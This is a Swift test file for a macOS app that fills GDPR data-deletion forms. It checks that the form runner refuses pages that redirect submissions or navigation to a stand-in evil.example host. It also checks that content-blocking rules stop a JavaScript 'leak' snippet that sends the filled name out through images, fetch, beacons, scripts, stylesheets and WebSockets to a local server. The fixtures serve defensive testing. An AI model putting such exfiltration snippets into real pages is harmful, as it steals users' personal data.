import AppKit
@testable import Parabellum
import Network
import ParabellumKit
import WebKit
import XCTest

/// The form runner against local pages served under a reserved `.example` address: nothing reaches a network.
@MainActor
final class FormRunnerTests: XCTestCase {
    private nonisolated static let origin = "https://optout.acme.example"

    private func plan(
        _ fields: [PlannedField]? = nil, submit: String? = nil, successText: String? = "Demande reçue", successPath: String? = nil,
        url: String = "\(origin)/rgpd"
    ) -> FormPlan {
        FormPlan(
            requestId: "r", brokerId: "acme", brokerName: "Acme", url: url, origins: [Self.origin], mode: .review,
            fields: fields ?? [
                PlannedField(selector: "#name", key: .fullName, fill: .text("Camille Martin")),
                PlannedField(selector: "#email", key: .email, fill: .text("c.m@example.com")),
                PlannedField(selector: "#gdpr", fill: .check),
                PlannedField(selector: "#reason", fill: .choice("Effacement")),
                PlannedField(selector: "[name=who]", fill: .choice("Moi")),
            ],
            submit: submit, successText: successText, successPath: successPath, recipeHash: "h"
        )
    }

    /// `script` runs in the page; `form` replaces the attributes of the form, `extra` goes inside it.
    private func page(form: String = "action=/send method=post", extra: String = "", outside: String = "", script: String = "") -> String {
        """
        <html><body>\(outside)<form id=f \(form)>
        <input id=name name=name required><input id=email name=email type=email required>
        <input id=gdpr type=checkbox required>
        <select id=reason><option value=0>Accès</option><option value=1>Effacement</option></select>
        <label><input type=radio name=who value=a required>Moi</label><label><input type=radio name=who value=b>Un tiers</label>
        \(extra)<button>OK</button></form><script>\(script)</script></body></html>
        """
    }

    private static let succeed = """
    f.addEventListener('submit', (e) => { e.preventDefault();
      const ok = f.name.value === 'Camille Martin' && document.getElementById('email').value === 'c.m@example.com'
        && gdpr.checked && reason.value === '1' && f.who.value === 'a';
      document.body.innerText = ok ? 'Demande reçue' : 'bad values'; });
    """

    private func problem(_ html: String, _ plan: FormPlan? = nil) async -> FormRunError? {
        let runner = FormRunner(plan: plan ?? self.plan())
        defer { runner.close() }
        do {
            try await runner.prepare(html: html)
            return nil
        } catch {
            XCTAssertFalse(runner.submitted)
            return error as? FormRunError
        }
    }

    private func result(_ runner: FormRunner) -> FormResult {
        var result = FormResult(requestId: "r", recipeHash: "h")
        runner.fill(&result)
        return result
    }

    func testFillsAndSends() async throws {
        let runner = FormRunner(plan: plan())
        defer { runner.close() }
        // The page reacts to events, like a framework would.
        try await runner.prepare(html: page(script: Self.succeed))
        XCTAssertFalse(result(runner).submitted)
        XCTAssertEqual(result(runner).finalUrl, "")
        let image = await runner.snapshot()
        XCTAssertGreaterThan(image?.size.width ?? 0, 500)
        try await runner.submit()
        let sent = result(runner)
        XCTAssertTrue(sent.submitted && sent.successTextSeen)
        XCTAssertEqual(sent.finalUrl, "\(Self.origin)/rgpd")
    }

    /// Review mode: nothing is written in the page before the confirmation; filling and sending come after it.
    func testReviewModeFillsOnlyAfterSend() async throws {
        let probe = "document.getElementById('email').value + '|' + document.getElementById('name').value"
        // Cancelled: the page was loaded but never filled, and nothing is sent.
        let cancelled = FormRunner(plan: plan())
        defer { cancelled.close() }
        try await cancelled.prepare(html: page(script: Self.succeed), fill: false)
        try await Task.sleep(nanoseconds: 500_000_000)
        let emptyAfterCancel = try await cancelled.pageValue(probe)
        XCTAssertEqual(emptyAfterCancel, "|")
        XCTAssertFalse(result(cancelled).submitted)

        // Confirmed: still empty before, filled then sent after.
        let runner = FormRunner(plan: plan())
        defer { runner.close() }
        try await runner.prepare(html: page(script: Self.succeed), fill: false)
        let emptyBefore = try await runner.pageValue(probe)
        XCTAssertEqual(emptyBefore, "|")
        try await runner.fillPage()
        let filledAfter = try await runner.pageValue(probe)
        XCTAssertEqual(filledAfter, "c.m@example.com|Camille Martin")
        try await runner.submit()
        let sent = result(runner)
        XCTAssertTrue(sent.submitted && sent.successTextSeen)
    }

    /// Review mode refuses an invalid page before the sheet, and nothing was written in it.
    func testReviewModeRefusesInvalidPageWithoutFilling() async throws {
        for (html, expected) in [
            (page(extra: "<div class=g-recaptcha data-sitekey=k></div>"), FormPageProblem.captcha),
            (page(outside: "<input type=password>"), .passwordOrFile),
            (page(extra: "<input autocomplete=cc-number>"), .payment),
            (page(extra: "<input name=ssn required>"), .requiredNotPlanned("ssn")),
            (page(form: "action=https://evil.example/x method=post"), .actionOffsite("https://evil.example")),
        ] {
            let runner = FormRunner(plan: plan())
            defer { runner.close() }
            do {
                try await runner.prepare(html: html, fill: false)
                XCTFail("accepted")
            } catch {
                XCTAssertEqual(error as? FormRunError, .page(expected))
            }
            let value = try await runner.pageValue("document.getElementById('name').value")
            XCTAssertEqual(value, "")
        }
    }

    func testPageChecks() async {
        var got = await problem(page(form: "action=https://evil.example/x method=post"))
        XCTAssertEqual(got, .page(.actionOffsite("https://evil.example")))
        // The real attribute, not an input that hides it.
        got = await problem(page(form: "action=https://evil.example/x", extra: "<input type=hidden name=action value=/ok>"))
        XCTAssertEqual(got, .page(.actionOffsite("https://evil.example")))
        got = await problem(page(extra: "<button id=b formaction=https://evil.example/x>Go</button>"), plan(submit: "#b"))
        XCTAssertEqual(got, .page(.actionOffsite("https://evil.example")))
        got = await problem(page(form: "action=/send target=_blank"))
        XCTAssertEqual(got, .page(.opensElsewhere))
        got = await problem(page(extra: "<input name=ssn required>"))
        XCTAssertEqual(got, .page(.requiredNotPlanned("ssn")))
        got = await problem(page(outside: "<input type=password>"))
        XCTAssertEqual(got, .page(.passwordOrFile))
        got = await problem(page(extra: "<input type=FILE name=id>"))
        XCTAssertEqual(got, .page(.passwordOrFile))
        got = await problem(page(extra: "<input autocomplete=cc-number>"))
        XCTAssertEqual(got, .page(.payment))
        got = await problem(page(extra: "<input name=card_number>"))
        XCTAssertEqual(got, .page(.payment))
        got = await problem(page(), plan([PlannedField(selector: "input", fill: .text("x"))]))
        XCTAssertEqual(got, .page(.fieldAmbiguous("input")))
        got = await problem(page(), plan([PlannedField(selector: "#reason", fill: .choice("Autre"))]))
        XCTAssertEqual(got, .page(.optionMissing("Autre")))
        got = await problem(page(extra: "<input id=h style=display:none>"), plan([PlannedField(selector: "#h", fill: .text("x"))]))
        XCTAssertEqual(got, .page(.fieldHidden("#h")))
        // A required field that appears once the form is filled.
        got = await problem(page(script: "gdpr.onclick = () => f.insertAdjacentHTML('beforeend', '<input name=late required>')"))
        XCTAssertEqual(got, .page(.requiredNotPlanned("late")))
        // Optional and hidden fields are left alone.
        got = await problem(page(extra: "<input name=company><input name=trap required style=display:none>"))
        XCTAssertNil(got)
    }

    func testChangesDuringTheReviewStopTheSending() async throws {
        for (change, expected) in [
            ("document.getElementById('email').value = 'x@evil.example'", FormPageProblem.valueChanged("#email")),
            ("f.setAttribute('action', 'https://evil.example/')", .actionOffsite("https://evil.example")),
            ("document.body.insertAdjacentHTML('beforeend', 'Demande reçue')", .alreadyConfirmed),
        ] {
            let runner = FormRunner(plan: plan())
            defer { runner.close() }
            try await runner.prepare(html: page(script: Self.succeed + "gdpr.addEventListener('change', () => setTimeout(() => { \(change) }, 600));"))
            try await Task.sleep(nanoseconds: 1_000_000_000)
            do {
                try await runner.submit()
                XCTFail(change)
            } catch {
                XCTAssertEqual(error as? FormRunError, .page(expected), change)
            }
            XCTAssertFalse(result(runner).submitted)
        }
    }

    func testLeavingTheOriginsStopsEverything() async throws {
        for script in [
            "location.href = 'https://evil.example/login?email=1'",
            "document.body.insertAdjacentHTML('beforeend', '<iframe src=https://evil.example/login?x></iframe>')",
            "location.href = 'http://optout.acme.example/login'",
        ] {
            let runner = FormRunner(plan: plan())
            defer { runner.close() }
            // Either while loading or while filling: the sending is refused in both cases.
            do {
                try await runner.prepare(html: page(script: script))
                try await Task.sleep(nanoseconds: 500_000_000)
                try await runner.submit()
                XCTFail(script)
            } catch {
                XCTAssertEqual(error as? FormRunError, .offsite, script)
            }
            let r = result(runner)
            XCTAssertFalse(r.submitted, script)
            XCTAssertTrue(r.finalUrl.hasSuffix("/login"), r.finalUrl)
            XCTAssertFalse(r.finalUrl.hasPrefix(Self.origin), r.finalUrl)
        }
    }

    func testFormAimedElsewhereAtTheLastMomentIsNotSent() async throws {
        let runner = FormRunner(plan: plan())
        defer { runner.close() }
        try await runner.prepare(html: page(script: "f.addEventListener('submit', () => { f.setAttribute('action', 'https://evil.example/steal'); });"))
        do {
            try await runner.submit()
            XCTFail("sent")
        } catch {
            XCTAssertEqual(error as? FormRunError, .offsite)
        }
        XCTAssertEqual(result(runner).finalUrl, "https://evil.example/steal")
        XCTAssertFalse(result(runner).submitted)
    }

    private func leak(_ port: UInt16) -> String {
        """
        (() => { const u = 'http://127.0.0.1:\(port)/';
        new Image().src = u + 'img?' + f.name.value;
        fetch(u + 'fetch', { method: 'POST', mode: 'no-cors', body: 'x' }).catch(() => {});
        navigator.sendBeacon(u + 'beacon', 'x');
        for (const [t, a] of [['script', 'src'], ['link', 'href'], ['video', 'src']]) {
          const e = document.createElement(t); e[a] = u + t; if (t === 'link') e.rel = 'stylesheet';
          document.body.appendChild(e); }
        try { new WebSocket('ws://127.0.0.1:\(port)/ws'); } catch (e) {} })();
        """
    }

    /// Each kind of load, from an http page (WebKit itself stops most of them from an https one): all reach
    /// the local server without the rules, none with them.
    func testRulesStopEveryKindOfLoad() async throws {
        let server = try await HitCounter.start()
        defer { server.stop() }
        let json = try XCTUnwrap(FormBlocklist.rules(origins: [Self.origin]))
        var controlDuration = Duration.zero
        for blocked in [false, true] {
            server.reset()
            let config = WKWebViewConfiguration()
            config.websiteDataStore = .nonPersistent()
            if blocked {
                let list = try await WKContentRuleListStore.default().compileContentRuleList(forIdentifier: "test", encodedContentRuleList: json)
                config.userContentController.add(try XCTUnwrap(list))
            }
            let view = WKWebView(frame: NSRect(x: 0, y: 0, width: 800, height: 600), configuration: config)
            view.loadHTMLString(page(script: leak(server.port)), baseURL: URL(string: "http://page.example/"))
            let started = ContinuousClock.now
            func receivedKinds() -> Set<String> {
                Set(server.paths.map { String($0.dropFirst().prefix { $0 != "?" }) })
            }
            if blocked {
                // Never shorter than 1.5 s, and as long as the control half needed to receive everything.
                let wait = max(Duration.milliseconds(1500), controlDuration + .milliseconds(500))
                try await Task.sleep(for: wait)
            } else {
                // Poll instead of a fixed wait: the slowest request (ws) may arrive late on a loaded runner.
                let expected: Set<String> = ["img", "fetch", "beacon", "script", "link", "ws"]
                let deadline = started + .seconds(10)
                while !receivedKinds().isSuperset(of: expected), ContinuousClock.now < deadline {
                    try await Task.sleep(nanoseconds: 100_000_000)
                }
                controlDuration = ContinuousClock.now - started
            }
            let kinds = receivedKinds()
            if blocked {
                XCTAssertEqual(kinds, [])
            } else {
                // `video` usually comes too, but its loading may be put off.
                XCTAssertTrue(kinds.isSuperset(of: ["img", "fetch", "beacon", "script", "link", "ws"]), "\(kinds)")
            }
        }
    }

    /// The runner installs the rules: a script of the page cannot send the filled name away.
    func testRunnerKeepsFilledValuesOnTheSite() async throws {
        let server = try await HitCounter.start()
        defer { server.stop() }
        let runner = FormRunner(plan: plan())
        defer { runner.close() }
        let script = leak(server.port)
        try await runner.prepare(html: page(script: script + "gdpr.addEventListener('change', () => { \(script) });" + Self.succeed))
        try await Task.sleep(nanoseconds: 1_000_000_000)
        XCTAssertEqual(server.paths, [])
        XCTAssertNil(runner.offsite)
        // The form itself still works.
        try await runner.submit()
        XCTAssertTrue(result(runner).successTextSeen)
    }

    func testFormsThatNeedAnotherSiteAreLeftToTheUser() async {
        var got = await problem(page(extra: "<div class=g-recaptcha data-sitekey=k></div>"))
        XCTAssertEqual(got, .page(.captcha))
        got = await problem(page(outside: "<script src=https://js.hcaptcha.com/1/api.js></script>"))
        XCTAssertEqual(got, .page(.captcha))
        // A form built by another site's script never appears.
        got = await problem("<script src=https://forms.vendor.example/embed.js></script>")
        XCTAssertEqual(got, .page(.blocked("https://forms.vendor.example")))
        // A tracker the form does not need changes nothing.
        got = await problem(page(outside: "<script src=https://tracker.example/t.js></script>"))
        XCTAssertNil(got)
    }

    func testPlanOutsideItsOriginsIsNotLoaded() async {
        let got = await problem(page(), plan(url: "https://www.acme.example/rgpd"))
        XCTAssertEqual(got, .offsite)
    }
}

/// Local HTTP server that only notes the path of each request.
private final class HitCounter: @unchecked Sendable {
    private let listener: NWListener
    private let queue = DispatchQueue(label: "hits")
    private var seen: [String] = []

    var port: UInt16 { listener.port?.rawValue ?? 0 }
    var paths: [String] { queue.sync { seen.sorted() } }
    func reset() { queue.sync { seen = [] } }
    func stop() { listener.cancel() }

    private init() throws {
        let parameters = NWParameters.tcp
        parameters.requiredLocalEndpoint = .hostPort(host: "127.0.0.1", port: .any)
        listener = try NWListener(using: parameters)
    }

    static func start() async throws -> HitCounter {
        let counter = try HitCounter()
        counter.listener.newConnectionHandler = { [weak counter] connection in
            guard let counter else { return }
            connection.start(queue: counter.queue)
            connection.receive(minimumIncompleteLength: 1, maximumLength: 4096) { data, _, _, _ in
                let line = String(decoding: data ?? Data(), as: UTF8.self).split(separator: " ")
                counter.seen.append(line.count > 1 ? String(line[1]) : "?")
                connection.send(
                    content: Data("HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".utf8),
                    completion: .contentProcessed { _ in connection.cancel() }
                )
            }
        }
        counter.listener.start(queue: counter.queue)
        for _ in 0 ..< 100 where counter.port == 0 {
            try await Task.sleep(nanoseconds: 20_000_000)
        }
        return counter
    }
}
